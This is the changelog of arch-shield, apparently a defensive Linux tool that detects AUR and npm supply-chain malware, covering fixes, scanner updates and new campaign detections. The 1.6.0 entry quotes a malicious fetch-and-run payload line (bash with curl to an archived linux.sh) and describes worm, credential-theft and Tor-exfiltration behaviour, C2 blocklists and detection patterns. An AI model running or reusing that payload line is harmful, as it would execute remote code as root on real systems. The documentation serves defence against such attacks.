# Changelog

All notable changes to arch-shield are documented here.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/), and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

---

## [1.6.2] — 2026-12-30

### Fixed — [3c] meldete die strenge Arch-Standardkonfiguration als Sicherheitslücke

Gemeldet aus einem echten `--harden`-Lauf auf CachyOS:

```
✗ [cachyos] SigLevel = unsicher: SigLevel = Required DatabaseOptional
⚠️  UNSICHERE REPO-CONFIG GEFUNDEN!
```

Das war ein Fehlalarm. `Required DatabaseOptional` ist die **strenge**
Arch-Standard-Einstellung: Pakete müssen signiert sein, nur die
Repo-Datenbank darf unsigniert bleiben. Ursache war ein Substring-Test
(`grep -E "TrustAll|Never|Optional"`), bei dem `Optional` auch in
`DatabaseOptional` steckt — der Check schlug damit auf *jedem* CachyOS- und
Standard-Arch-System an und empfahl einen `sed`, der im konkreten Fall nichts
ändert.

**Umsetzung: pacman-conf als Quelle der Wahrheit statt eigenem INI-Parser.**
Ein erster Entwurf baute die Sektionen selbst nach; der Dual-Review zeigte
drei Abweichungen von pacman, zwei davon still (letzte `SigLevel`-Zeile
gewinnt, partielle Werte erben `[options]`, `Include =` in Repo-Sektionen).
Jetzt werden die aufgelösten Werte von `pacman-conf --config=… --repo-list`
und `pacman-conf --repo=<name> SigLevel` gelesen — damit sind `Include`,
Vererbung, Mehrfachzeilen und die `Package*`/`Database*`-Präfixe automatisch
korrekt.

- **Bewertung nur auf Paketebene, korrekt nach pacman-Semantik:**
  `PackageRequired` = ok, `PackageOptional` = unsicher (unsignierte Pakete),
  `PackageNever` = kritisch, `PackageTrustAll` = **Warnung**, nicht kritisch
  (Signatur bleibt Pflicht, nur die Vertrauensstufe wird nicht geprüft —
  die alte Textausgabe „hebt die Paketsignatur-Prüfung auf" war falsch).
- **`[options]` wird nicht mehr als Repo gezählt**, und der globale Check
  (3b) greift nicht mehr per `grep "^SigLevel.*Required"` über die ganze
  Datei (ein strenges Repo konnte einen unsicheren Globalwert verdecken).
  Die frühere Doppelmeldung derselben Zeile durch 3b und 3c ist entfallen.
- **„Nicht prüfbar" erscheint nie mehr als „OK":** fehlende/unlesbare Datei,
  fehlendes `pacman-conf` oder eine für pacman unparsebare Config führen zu
  einer expliziten Warnung (`PACMAN_SIG_AUDITED=false`), nicht zum grünen
  Haken.
- **Ehrliche Zählung:** „7 Repos geprüft: alle erzwingen Paketsignaturen
  (1 eigene SigLevel, 6 erben [options])" statt „Alle 1 Repos".
- **`LocalFileSigLevel`** wird als Hinweis gemeldet (`pacman -U` akzeptiert
  unsignierte Dateien) — bewusst ohne Wertung, weil selbst gebaute
  AUR-Pakete unsigniert sind.

**Test:** Harness `test-siglevel.sh` extrahiert die echte Funktion und die
echten 3b/3c-Blöcke aus dem Skript und prüft 15 Fälle gegen `pacman-conf` als
Ground Truth: Standard-Arch, CachyOS (der gemeldete Fall), partielles
`DatabaseOptional` (erbt Required), `Optional`, `PackageOptional`,
`Never`, zwei SigLevel-Zeilen, Header mit Leerzeichen, `Required TrustAll`,
global `Optional TrustAll`, global `Required DatabaseOptional`, fehlende
Datei, Verzeichnis statt Datei, unparsebare Config. **15/15 PASS** auf Host
und im Distrobox-Container; `bash -n` sauber; echter Host jetzt
„7 Repos geprüft: alle erzwingen Paketsignaturen".

**arch-shield-Änderungen (v1.6.2):** `SCRIPT_VERSION` 1.6.2, Changelog +
Version-History, README-Badges. Der aur-scan-Pin bleibt v2.6.1; Scan-Module,
Grep-Filter und C2-Blocklist unverändert.

## [1.6.1] — 2026-12-30

### Changed — aur-scan-Pin v2.6.0 → v2.6.1

Recherche-Stand 30.12.2026: **keine neue AUR-Angriffswelle** seit dem 11.12.-Release
(Arch-News unverändert, Monthly Report 11/2026 nennt kein Reopen-Datum, traur-
Incident-Register endet am 25.11., AUR-Account-Erstellung und Adoptionen bleiben
gesperrt). Die Dezember-Kampagnen (AdalFlow/PyPI, pyXCP, Anacron/Debian, GoJSON)
sind nicht AUR-spezifisch. Der Pin zieht dennoch nach, weil v2.6.1 zwei
**gemessene Erkennungslücken** und drei **gemessene False Positive** schließt:

**Neue Erkennung (Payloads in committeten Repo-Dateien):**

- **ATOMIC-016** — Text-Payload in einer committeten Helper-Datei (`/.helper.sh`,
  von `prepare()`/`build()`/`package()` oder dem Install-Scriptlet aufgerufen;
  DirtyBlanket-Wurm, `xsnow`-Dropper B8). Pipe-to-Shell, `base64 -d | sh`,
  Fetch-nach-`/tmp`-und-Ausführen, Tor-Proxy, `known_hosts`-Sweep, Reverse-Shell,
  Shell-RC-Write, Backdoor-Artefakte. Critical bei nachgewiesenem Aufruf.
- **ATOMIC-017** — als Font/Medien-Datei deklarierter Code (B12: `glanced`,
  `tokentracker-cli`, `tokentracker-bin`, `claude-config-bin` — JS in Fake-`.woff2`),
  inklusive Polyglot mit gültigem Magic-Prefix.
- **ATOMIC-018** — Scan-Truncation wird als High gemeldet (Decoy-Flut kann keinen
  Payload mehr unsichtbar machen, ohne dass das Ergebnis „unvollständig" sagt).

**Behobene False Positive (auf dem eigenen System gemessen, `aur-scan system`):**

- **FUNC-001** feuerte auf `neofetch`/`fastfetch`-artigen Dateinamen im
  `package()` (`install -Dm755 neofetch …`).
- **PERSIST-003** feuerte auf `google-chrome`, weil das Paket einen
  Upstream-Cronjob *entfernt* (`rm -r "$pkgdir"/etc/cron.daily/`).
- **DEEP-001** (Critical) feuerte auf `sdrsharp` über `unzip` + `… | install
  /dev/stdin` (Icon-Pipeline).

Verifikation: `aur-scan system --rescan` über alle 13 installierten AUR-Pakete →
0 Findings, keine IOC-Namens-Treffer; `aur-scan` v2.6.1 mit 306 Core-Tests
(0 failed) im Distrobox-Container `aur-shield-test`.

**arch-shield-Änderungen (v1.6.1):**

- `AUR_SCANNER_PIN` v2.6.0 → v2.6.1, `SCRIPT_VERSION` 1.6.0 → 1.6.1,
  README-Badge aktualisiert, Version-History ergänzt.
- Keine Änderung an Scan-Modulen, Grep-Filtern oder der C2-Blocklist nötig — die
  IOC-Datenbank ist unverändert (keine neuen permanent-bösartigen Indikatoren).

## [1.6.0] — 2026-12-11

### Added — Wave-4-Kampagnen-Abdeckung (DirtyBlanket-Wurm, Okt-2026-Typosquat-Welle)

Zwei seit August 2026 neue Angriffskampagnen (Recherche Stand 11.12.2026) sind jetzt
über die eingebauten IOC-Filter und den gebundenen aur-scan (v2.6.0) abgedeckt:

**1) „DirtyBlanket"-Wurm (npm, 29.09.2026, SafeDep):** 9 Typosquat-npm-Pakete
(`xeprews`, `express-nodejs`, `react-nodejs`, …) mit Wurm-`preinstall`-Hook; Payload
(`hellscripter/install-scripts` auf Codeberg/GitFlic, gespiegelt über **unpinned
web.archive.org-Snapshots**) läuft als modifizierter CHAOS-RAT mit randomisierten
Setting-Keys als Fake-systemd-„Font Rendering Service" (`systemd-fontd`), C2 über
Tor-Proxy-Env (`HTTP_PROXY=http://127.0.0.1:9050`). Der Wurm klaut SSH-Keys, springt
per Batch-SSH über alle `known_hosts`-Hosts (auch root), poisont alle AUR-`.install`-Dateien
der gestohlenen Keys und republished npm-Pakete mit gestohlenen `.npmrc`-Tokens.

**2) „marchos1as"-Typosquat-Welle (AUR, 13./14.10.2026):** 16+ Near-Miss-Klone von
vertrauten Tools (`yyay`, `ya`, `paur`, `brave-origin-bin`, `bfave-bin`, `dropbpx`,
`droopbox`, …). Byte-identischer legitimer Upstream-Tarball (Checksumme ✓), Payload
top-level in der committed `.install`-Datei: `bash <(curl -L
'https://web.archive.org/web/https://gitflic.ru/hellscripter/install-scripts/raw/linux.sh' 2>/dev/null)`
als Root bei jedem Pacman-Install/Upgrade.

**arch-shield-Änderungen (v1.6.0):**

1. **npm/bun-Cache-Filter erweitert** (4 Stellen: System-Scan `[4/6]`, Logs-Script,
   Emergency-Sektion, Emergency-Verify): `nextfile-js` + alle 9 DirtyBlanket-npm-Namen.
2. **Neuer Check `[4b/6] AUR Typosquat-Clones`** (System-Scan): `find` über die
   AUR-Helper-Clone-Caches (`~/.cache/yay`, `~/.cache/paru/clone`, …) gegen die 16 gebannten
   Typosquat-Namen. Bewusst AUSGESCHLOSSEN: 2-Zeichen-Namen (`ay`/`ya`, FP-Falle) und
   `firefox-git(-bin)` (hijacked-then-restored legit — der Name ist nicht bösartig).
3. **systemd-Service-Grep erweitert** (Emergency-Sektion, 2 Stellen): `systemd-fontd`
   + `font[-_ ]?rendering` (DirtyBlanket-RAT-Persistenz als „Font Rendering Service").
4. **Artifacts-Find erweitert**: `systemd-fontd*` als Malware-Artefakte in
   /tmp, /var/tmp, /dev/shm, ~/.cache, ~/.local/share.
5. **Archiv-Laundering-Detektion im Cache-Cleanup**: `grep -rl` auf gebaute PKGBUILD-/.install-Caches
   um `gitflic` und unpinned `archive.org/web/(https|\*)` erweitert.
6. **aur-scan-Pin: v2.5.3 → v2.6.0** (install_aur_scanner-Tag) — bringt im Scanner
   selbst: 4 neue Regeln ATOMIC-013/014/015 + PERSIST-007, NAME-001-Typosquat-Heuristik
   (OSA-Damerau), IOC-Runde 3 (47 Indikatoren), AurPackage-IOC im Scan-Flow.
7. **Doku**: wiki/Threat-Intelligence.md um Wave-4-Abschnitt ergänzt; Regelzähler
   90 → 94 (Script, beide READMEs).

### Changed
- `SCRIPT_VERSION` 1.5.5 → 1.6.0, README-Badges aktualisiert.

### Security Notes
- Der aur-malware-check-Community-Feed wird weiterhin live aktualisiert (Modul 7)
  und liefert die Okt-Welle unabhängig dazu.
- `aur-scan system` ([2/6]) erkennt die Welle auch in *installierten* Paketen über
  die neue AurPackage-IOC (Paketname matcht, auch bei byte-identischem Upstream).
- Wichtig: aurweb 6.5.0 (11.08.2026) — Adoption braucht jetzt Maintainer-Approval
  (14-Tage-Auto-Reject), Registrierungen bleiben geschlossen. Kein Handlungsbedarf
  für arch-shield; Doku-Update in Threat-Intelligence.md.

---

## [1.5.5] — 2026-09-30

### Fixed — Shell-Startfehler bei fehlenden aur-scan-Integrations-Dateien (alle Distributionen/Shells)

Gemeldetes Symptom (SSH-Login auf fremdem Host): Jede fish-Shell crashte beim Start
mit `source: Fehler beim Einladen von '/usr/share/aur-scan/integration.fish'`,
weil in der Shell-Config eine **bare** (ungeschützte) `source`-Zeile stand und die
Datei auf dem Zielsystem fehlte (Binary vorhanden, `/usr/share/aur-scan/` leer).
Das betraf alle Shells (bash/zsh/fish/nu) und alle unterstützten Distributionen,
auf denen arch-shield die Shell-Integration eingerichtet hatte und die
Dateien später verschwanden (AUR-Removal, pacman-Cleanup, Teildeinstallation).

**1) Guarded source-Blöcke statt bare `source`-Zeile** (`install_shell_integration`):
arch-shield schreibt jetzt einen existenzgeprüften Block in die jeweilige Shell-Config,
sodass ein fehlendes File die Shell-Start nicht mehr stört:

| Shell | Generierter Guard |
|-------|-------------------|
| bash | `if [[ -f /usr/share/aur-scan/integration.bash ]]; then source ...; fi` |
| zsh | `if [[ -f /usr/share/aur-scan/integration.zsh ]]; then source ...; fi` |
| fish | `if test -f /usr/share/aur-scan/integration.fish; source ...; end` |
| nu | `if ('/usr/share/aur-scan/integration.nu' \| path exists) { source ... }` |

**2) Migration bestehender Installationen** (`migrate_shell_integration`):
Vorhandene bare-Zeilen werden idempotent auskommentiert und durch den guarded
Block (Marker: `# arch-shield: guarded aur-scan source`) am Dateiende ersetzt —
auch Whitespace-/Indentations-Varianten werden erfasst. DRY_RUN zeigt die
Migration nur an.

**3) Repair-Pfad bei vorhandenem Binary** (`install_aur_scanner`):
Bisher meldete arch-shield "bereits installiert" und prüfte nicht, ob die
Integrations-Dateien noch da sind (genau der Zustand: Binary ja, Files nein →
Guard macht den Scan still abgeschaltet). Jetzt: Bei `aur-scan`-Binary ohne
vollständige Integrations-Dateien repariert die neue Funktion
`repair_aur_scanner_files()` die vier Dateien:

- Download des **signed Release-Tags** (`AUR_SCANNER_PIN`, momentan v2.5.3) als
  codeload-Tarball via curl/wget (60-s-Timeout),
- **SHA256-Integritätsprüfung** vor dem Entpacken gegen eingebrannten Hash —
  Mismatch bricht den Repair hart ab (Supply-Chain-Schutz),
- Installation ausschließlich als `install -Dm644` (root:root, keine exec-Bits,
  nichts wird ausgeführt — kein `curl \| sudo bash`-Muster),
- Temp-Verzeichnis via mktemp mit Cleanup.

**4) Single Source of Truth für den Pin** (`AUR_SCANNER_PIN`):
Build-Klon, Repair-Download und Log-Meldungen lesen jetzt dieselbe Konstante
statt duplizierter "v2.5.3"-Strings.

### Changed

- `SCRIPT_VERSION` 1.5.4 → 1.5.5.

### Verified

- **Syntax**: `bash -n` clean.
- **Dual-LLM-Review**: Cross-Review mit nemotron-3-ultra (Ollama Cloud);
  alle kritischen Findings (Checksum, stille return-0-Fehler, sed-Robustheit,
  nu-Löschpräzision, grep -q, Pin-Dedupe) umgesetzt.
- **Distrobox (Arch, aur-shield-test)**:
  - Migration: bare-Zeile → guarded Block, idempotent (2. Lauf = no-op) ✓
  - Repair: Fake-Binary + geleertes `/usr/share/aur-scan/` → SHA256-Prüfung
    bestanden, 4 Dateien wiederhergestellt (644) ✓
  - fish lädt config.fish ohne Fehler; `paru` ist Wrapper-Funktion aus der
    Integration ✓
  - Negativtest: Integrations-Datei temporär entfernt → fish-Start rc=0,
    Guard greift wie erwartet ✓

## [1.5.4] — 2026-09-26

### Changed — aur-scanner-Pin v2.5.2 → v2.5.3 (ehrliche Multi-Package-Semantik)

Kurz nach dem v1.5.3-Pin-Update ergab der Security-Architektur-Nachreview des
v2.5.2-Merges einen fundamentalen Befund: Die "Skip"-Semantik des aur-scan-hooks
war nicht real — ein pacman-PreTransaction-Hook kann keine einzelnen Targets
entfernen; das CRITICAL-Paket wurde mitinstalliert, während die Warnung das
Gegenteil behauptete (False Assurance). v2.5.3 korrigiert das:

- **Ehrliche Warnung**: benennt die betroffenen Pakete und sagt ausdrücklich,
  dass sie MITINSTALLIERT werden, sofern der Nutzer nicht abbricht; inkl.
  Config-Hinweis für fail-closed.
- **Neue Config-Option** `multi_package_policy = "warn" | "abort"` (Default
  `warn`) in `/etc/aur-scanner/config.toml` — `abort` stellt fail-closed für
  ALLE Transaktionsgrößen wieder her.
- `decide_hook_outcome` mit Policy-Parameter; Semantik-Doku im
  `MultiPackagePolicy`-Enum; CHANGELOG-Korrekturblock im 2.5.2-Eintrag.

- **Pin**: `git clone --branch v2.5.2` → `v2.5.3` (4 Stellen inkl. Log-Meldungen).
- **Version**: `SCRIPT_VERSION` 1.5.3 → 1.5.4.
- **Zweit-Review-Nacharbeit** (verspätet eingetroffene Voll-Findings des 1.5.3-Reviews):
  - Status-Anzeige (Z.2150): Der Hinweis "pacman -S aur-scanner (AUR) für neue Version"
    war ein Downgrade-Pfad — das AUR-Paket ist v2.0.0 und seit dem Fork-Build obsolet.
    Jetzt: Neu-Ausführung von arch-shield baut den aktuell gepinnten Fork-Tag.
  - SECURITY-GUIDE.de.md: Komponententabelle zeigte noch v2.0.0 + falschen
    `/usr/bin/`-Pfad → v2.5.3 / `/usr/local/bin/` (die englische Version war in
    v1.5.3 bereits korrigiert worden, die deutsche verpasst).
  - Detektions-Regelzahl: bereits in v1.5.3 von 87 → 90 synchronisiert (autoritativ
    nachgemessen via `aur-scan rules`: 90 statische Regeln in v2.5.3).

### Verified

- **Syntax**: `bash -n` clean.
- **Dual-LLM-Review** des v2.5.3-Fixes: APPROVED (beide Reviewer, alle 4 Forderungen).
- **Getestet im Arch-Container**: ks-aur-scanner v2.5.3 317/317 Tests grün
  (inkl. multi_package_policy-Tests); Pin-Tag v2.5.3 am Fork verifiziert.

## [1.5.3] — 2026-09-26

### Changed — aur-scanner-Pin aktualisiert: v2.2.0 → v2.5.2

`install_aur_scanner()` klont beim Installieren des Scanners weiter das Fork-Repo, aber mit einem veralteten Versions-Pin: `--branch v2.2.0` (August). Seitdem hat der ks-aur-scanner drei Releases erhalten, die für die Detection relevant sind:

- **v2.5.0** (2026-08-06): IOC-Datenbank-Erweiterung Runde 2 (PKGBUILD-/Snapshot-Hashes der Wave 3, X25519-C2-Pubkey, eBPF-Map-Namen, June-Wave-C2).
- **v2.5.1** (2026-09-25): `validator` als 7. Disguise-Name in ATOMIC-011/012 — schließt die sudo-freie Ausführungsform des openconnect-sso-Anker-Pakets (Juli-2026-Wave) auf.
- **v2.5.2** (2026-09-26): aur-scan-hook überspringt bei Multi-Package-Transaktionen das CRITICAL-Paket mit Warnung statt die gesamte Transaktion abzubrechen (Single-Package bleibt fail-closed); HIGH- und CRITICAL-Skip-Hinweise werden nun unabhängig ausgegeben.

Ohne den Pin-Update würde eine Neuinstallation von arch-shield einen Scanner ohne diese Detection-Fähigkeiten bauen.

- **Pin**: `git clone --branch v2.2.0` → `v2.5.2` (inkl. Log-Meldungen).
- **Referenz-Kommentar** (Wave-3-Loader-Check): "aur-scan 2.2.0" → "aur-scan 2.5.2".
- **Review-Nacharbeit (Zweit-Review)**: SECURITY-GUIDE.md-Tabelle der installierten Komponenten aktualisiert (aur-scanner v2.0.0/`/usr/bin/` → v2.5.2/`/usr/local/bin/`); Detektions-Regelzahl repo-weit 87 → 90 (README, README.de, SECURITY-GUIDE, Script — v2.5.2 lädt 90 Regeln, verifiziert via `aur-scan rules`).
- **Version**: `SCRIPT_VERSION` 1.5.2 → 1.5.3.

### Verified

- **Syntax**: `bash -n` clean.
- **Dual-LLM-Code-Review**: Code-Qualität + Security-Architektur.
- **Getestet in Arch-Container**: Clone/Build des gepinnten v2.5.2-Tag verifiziert.

## [1.5.2] — 2026-09-05

### Fixed — Veraltete `/usr/bin/aur-scan`-Pfade (Fork-Installation)

Die generierten Pacman-Hooks und der Weekly-Timer referenzierten noch die alten `/usr/bin/`-Pfade des entfernten AUR-Pakets `aur-scanner`. Da die Binaries seit v1.5.0 aus dem Fork-Repo nach `/usr/local/bin/` installiert werden, brachen `paru`/`pacman` mit `Kann Abhängigkeiten nicht erfüllen` ab.

- **Post-Install-Hook** (`install_pacman_post_hook`): `Exec = /usr/bin/aur-scan system` → `/usr/local/bin/aur-scan system`; die fehlerhafte `Depends = aur-scanner`-Zeile entfernt (das AUR-Paket existiert nicht mehr — `Depends` ließ pacman die Transaktion abbrechen).
- **Pre-Install-Hook** (`install_pacman_pre_hook`): `Exec = /usr/bin/aur-scan-hook` → `/usr/local/bin/aur-scan-hook` (sowohl im manuellen `tee`-Hinweis als auch im installierten Hook); `command_exists`-Prüfung auf `/usr/local/bin/aur-scan-hook` korrigiert.
- **Weekly-Timer** (`install_weekly_timer`): `/usr/bin/aur-scan system` → `/usr/local/bin/aur-scan system`.
- **Version**: `SCRIPT_VERSION` 1.5.1 → 1.5.2.

### Verified

- **Dual-LLM-Code-Review**: Code-Qualität + Security-Architektur (2 parallele Reviews)
- **Getestet in frischer Arch-Distrobox** (`archlinux:latest`): Hook-Generierung, `bash -n`-Syntaxcheck, Pfad-Konsistenz (keine `/usr/bin/aur-scan`-Referenzen mehr).

## [1.5.1] — 2026-08-09

### Fixed — `build_dir: unbound variable` crash + wirkungsloses Temp-Cleanup

Ein echter Bug wurde beim Test in einer frischen Arch-Distrobox gefunden und behoben.

- **Crash am Ende von `protect`**: `install_aur_scanner()` nutzte eine `local build_dir`-Variable in einem `trap 'rm -rf "$build_dir"' RETURN`. Ein `RETURN`-Trap feuert auch beim Return des **Callers** erneut — dort ist die `local`-Variable bereits zerstört, sodass der Trap unter `set -u` mit `build_dir: unbound variable` crashte. Der `protect`-Lauf endete mit Exit-Code 1, obwohl alle 6 Schutzmaßnahmen erfolgreich installiert waren.
- **Wirkungsloses Cleanup**: Da `local`-Variablen beim Funktions-Return zerstört werden, war `${build_dir:-}` im Trap immer leer → `rm -rf ""` → No-op → das temporäre Build-Verzeichnis (`/tmp/arch-shield-aur-scanner-build.*`) leakte bei jedem Lauf.
- **Fix**: `build_dir` ist jetzt die **globale** Variable `AUR_SCAN_BUILD_DIR` (konsistent mit dem bestehenden `AUR_SCAN_CHECK_DIR`-Muster). Das Cleanup übernimmt der globale `cleanup_temp`-EXIT-Trap. Kein Crash, kein Temp-Dir-Leak.
- **Fehlerisolierung in `install_protection()`**: Die 6 Sub-Installationen werden jetzt mit `|| log_wrn "Schritt X/6 fehlgeschlagen — fahre fort"` abgesichert, damit ein Teilfehler nicht mehr den gesamten `protect`-Lauf abbricht (partielle Installation).
- **Temp-Datei-Leak in `install_auditd_monitoring()`**: `rules_file` wird jetzt auch bei `cp`-Fehler aufgeräumt.

### Verified

- **Dual-LLM-Code-Review**: Code-Qualität + Security-Architektur (2 parallele Reviews)
- **Getestet in frischer Arch-Distrobox** (`archlinux:latest`): `protect` läuft sauber (Exit 0, kein Crash, kein Temp-Dir-Leak), Malware-Erkennung (simuliertes `atomic-lockfile` im npm-Cache → KRITISCHER FUND) funktioniert, Idempotenz bestätigt.

## [1.5.0] — 2026-08-05

### Added — "Atomic Arch Wave 3" (July/Aug 2026) two-stage loader/stealer coverage

A third wave of the Atomic Arch campaign (AUR push lockdown since 2026-08-01)
uses a two-stage attack: a C loader executed as **root via
`sudo "$srcdir/optimizer"` inside `build()`** — *before* any pre-install hook can
scan it — which bootstraps a private Tor client, downloads a Rust
infostealer/RAT/SSH-worm from a `.onion` C2, and launches it via
`systemd-run --user --scope`. Stage 2 exfiltrates credentials/crypto/browser data
over Tor disguised as `argv[0]=dbus-daemon`.

- **New Wave-3 Loader-Check (emergency scan, step 6/7)**: Detects
  - private Tor bootstrap artifacts under `/tmp` (`/tmp/tb`, `/tmp/.torrc`)
  - stage-2 drop path `/dev/shm/.agent.bin`
  - Tor-exfil process masquerading as `dbus-daemon` (with `AllowSingleHopCircuits`)
  - `security.selinux` reinfection-marker xattr (value `0x01`) on `/etc/resolv.conf`, `/run/utmp`, etc.
  - Wave-3 systemd services (randomized names, `ExecStart` pointing at `/tmp/tb`/`.agent.bin`)
    including **transient units** started via `systemd-run`
- **C2 blocklist**: blocks `temp.sh` and `archive.torproject.org` (blocking the
  Tor-bundle download neuters the stage-1 loader). Deliberately does **not** block
  the whole `torproject.org` TLD, to avoid breaking legitimate Tor usage. The
  Wave-3 C2 `.onion` is documented in `/etc/hosts` for reference. Applies to both
  `install_c2_blocking()` and the daily-update script.
- **aur-scanner upgraded to v2.2.0** in `install_aur_scanner()` — includes the
  new ATOMIC-005..010 Wave-3 detection rules.

### Changed
- Scan step numbering updated to [7/7] (new Wave-3 check inserted).
- Hardcoded detection-rule count corrected from "118" to "87" (actual builtin rules).
- Daily-update C2 rewrite uses `RUN_SU` (root/sudo/doas) instead of hardcoded `sudo`.

### Verified
- **Dual-LLM code review** (code-quality + security-architecture) — all HIGH and
  CRITICAL findings addressed (C2-blocklist collateral damage, xattr value check,
  transient-unit coverage, `RUN_SU` privilege handling).
- **Tested in a fresh Arch Distrobox container** (`aur-shield-test`,
  `archlinux:latest`): `bash -n` passes, `arch-shield.sh --dry-run status` runs,
  aur-scanner v2.2.0 scans simulated Wave-3 loaders correctly.
- aur-scanner v2.2.0: full workspace test suite passes (**275 tests**, incl.
  ATOMIC-005..010 positive/negative cases).

---

## [1.4.6] — 2026-07-11

### Fixed — install_aur_scanner() hardened per security review

| Issue | Fix |
|-------|-----|
| SUDO_BIN hardcoded to sudo — broke doas support | Preserve find_sudo() result; never overwrite SUDO_BIN |
| Temp dir fallback race condition (fixed path) | mktemp -d only; trap + RETURN for atomic cleanup |
| cargo build --all deprecated since 2020 | --workspace instead |
| --locked without checking Cargo.lock | Only add --locked when Cargo.lock exists |
| rust package name assumed for all distros | Manjaro uses rustup; auto-detected via DISTRO_ID |
| Path typo /usr/share/aur-scanner/ | Consistent /usr/share/aur-scan/ everywhere |
| cd error ignored | cd build_dir || { log_err ...; return 1; } |
| trap missing for build dir cleanup | trap rm -rf build_dir RETURN |

### Verified
- Distrobox Arch Linux: `cargo build --release --workspace` → success
- `aur-scan` 2.1.0 runs correctly
- arch-shield.sh v1.4.6 starts, menus work

---

## [1.4.5] — 2026-07-10

### Added — aur-scanner jetzt aus Fork-Repo (v2.1.0)

- `install_aur_scanner()` baut **nicht mehr** das veraltete AUR-Paket `aur-scanner` (v2.0.0), sondern **direkt aus dem leckminartor-Fork**:
  https://github.com/leckminartor/ks-aur-scanner.git (Tag `v2.1.0`)
- Enthält alle **Atomic-Arch-5-Wave-Erkennungen** (v2.1.0)

### Atomic-Arch 5-Wave Coverage (v2.1.0)
| Wave | Angriffsmethode | Erkennung |
|------|----------------|-----------|
| W1 | `npm install atomic-lockfile` | ATOMIC-001 + ATOMIC-002 |
| W2 | `bun add js-digest` + `.hook` Files | ATOMIC-001/002 + **.hook-Scanning** |
| W3 | Obfuscated `bun add nextfile-js` | ATOMIC-001 erweitert + De-obfuscation |
| W4 | ALPM `.hook` File Delivery | **NEU: .hook File Discovery** |
| W5 | Shell-RC Injection (fish/zsh/profile.d) | ENV-003 erweitert |
| — | `~/.local/bin/sudo` Credential Shim | **NEU: ATOMIC-004** |

### Verified
- Build in Distrobox Arch Linux (Rust 1.96.0) — 6m 48s
- `aur-scan` 2.1.0 läuft korrekt
- arch-shield.sh v1.4.5 startet, erkennt Distro/Shell, Menüs funktionieren

---

## [1.4.4] — 2026-06-26

### Fixed
- **Critical**: Pre-Install Hook broke `cachy-update` when paru builds AUR packages in aurbuild chroot
- Hook had `AbortOnFail` but no binary existence check — `call to execv failed` in chroot
- Fix: `/bin/sh -c` wrapper gracefully skips hook when `aur-scan-hook` binary is absent
- `AbortOnFail` preserved on host — malware detection still blocks transactions

### Changed
- `install_pacman_pre_hook()`: validates hook content (not just existence) before skipping — auto-updates outdated hooks
- `install_pacman_post_hook()`: same content validation
- `show_status()`: shows ⚠ warning for outdated hooks

### Verified
- Live test: `cachy-update` + `paru -S google-chrome` working
- Chroot test: `mkarchroot` installs 152 packages without abort
- Dual LLM review: both APPROVED (qwen3-coder + deepseek)
- Pacman source code analysis: `alpm_wordsplit()` correctly handles single-quotes

---

## [1.4.3] — 2026-06-23

### Fixed
- 5 findings from dual code review (qwen3-coder:480b + deepseek-v4-pro)
- Quoting issues in several variables
- Race condition in pacman hook execution
- Robustness improvements in error handling

### Changed
- Improved error messages for missing dependencies
- Enhanced dry-run output for better readability

---

## [1.3.0] — 2026-06-23

### Added
- 🛡️ **Protection module** — Shell integration (bash, zsh, fish, nu), pacman pre/post-install hooks, weekly systemd timer
- 🔧 **Hardening module** — eBPF hardening via sysctl, build isolation (paru chroot), repo SigLevel verification, AUR helper configuration
- 🚨 **Emergency recovery** — Guided 9-step recovery for confirmed infections
- 🔄 **Threat-intel update** — IOC database updates from community feeds (git pull, HedgeDoc, Arch News)
- 📊 **Status module** — Overview of all installed protection measures
- 📦 **Package check** — Check individual AUR package against all databases
- `--dry-run` mode for all commands
- Haftungsausschluss (disclaimer: no warranty, no liability, use at own risk)
- SECURITY-GUIDE.md

### Changed
- Expanded IOC database integration (1,935+ known infected packages)
- Enhanced PKGBUILD analysis (118 detection rules)
- Improved scan output with color-coded results

---

## [1.0.0] — 2026-06-22

### Added
- 🔍 **System scan** — 6-layer scan: IOC packages, PKGBUILD analysis, eBPF rootkit, npm/bun cache, systemd persistence, pacman log
- Interactive menu
- Basic command-line interface (`scan`, `all`, `help`)
- GPL-3.0-or-later license
- Initial README
- Response to Atomic-Arch Supply-Chain Attack (June 2026)

---

## Version History Summary

| Version | Date | Key Features |
|---------|------|--------------|
| 1.0.0 | 2026-06-22 | Initial release: System scan, 6-layer detection |
| 1.3.0 | 2026-06-23 | Protection, hardening, emergency recovery, threat-intel updates |
| 1.4.3 | 2026-06-23 | Code review fixes (qwen3-coder + deepseek-v4-pro) |
| 1.4.4 | 2026-06-26 | Pre-Install Hook chroot fix (/bin/sh -c wrapper) |
| 1.4.5 | 2026-07-10 | aur-scanner aus Fork-Repo gebaut (v2.1.0, Atomic-Arch-5-Wave-Coverage) |
| 1.4.6 | 2026-07-11 | install_aur_scanner() gehärtet (Security-Review: SUDO_BIN, mktemp-Race, --workspace, --locked bedingt, Pfad-Typos) |
| 1.5.0 | 2026-08-05 | Wave-3 loader/stealer coverage (Tor-C2, stage-2, dbus masquerade), C2 blocklist + torproject.org, aur-scanner v2.2.0 |
| 1.5.1 | 2026-08-09 | Fix: `build_dir: unbound variable` crash + wirkungsloses Temp-Cleanup (globale Variable + EXIT-Trap), Fehlerisolierung in install_protection(), rules_file-Leak behoben |
| 1.5.2 | 2026-09-05 | Fix: veraltete `/usr/bin/aur-scan`-Pfade in Pacman-Hooks + Weekly-Timer → `/usr/local/bin/` (Fork-Installation), `Depends = aur-scanner` aus Post-Install-Hook entfernt |
| 1.5.3 | 2026-09-26 | aur-scanner-Pin v2.2.0 → v2.5.2 (validator-Disguise-Name, IOC-Runde-2, Multi-Package-Critical-Skip im Hook) |
| 1.5.4 | 2026-09-26 | aur-scanner-Pin v2.5.2 → v2.5.3 (ehrliche Multi-Package-Warnung, `multi_package_policy`-Config warn|abort, False-Assurance-Fix) |
| 1.5.5 | 2026-09-30 | Fix: Guarded shell-integration source (alle 4 Shells) + Migration bare→guarded + Repair fehlender Integrations-Dateien (SHA256-verifiziert) |
| 1.6.0 | 2026-12-11 | Wave-4-Abdeckung: DirtyBlanket-Wurm (npm-IOCs, systemd-fontd, Tor-Proxy) + Okt-2026-Typosquat-Welle (16 gebannte Namen, Archiv-Laundering-Grep), aur-scan-Pin v2.6.0 |
| 1.6.1 | 2026-12-30 | aur-scan-Pin v2.6.1: Payloads in committeten Repo-Dateien (ATOMIC-016/017/018) + drei gemessene False Positive behoben (FUNC-001 `*fetch`-Dateinamen, PERSIST-003 Cron-Löschung, DEEP-001 `unzip`+/dev/stdin) |
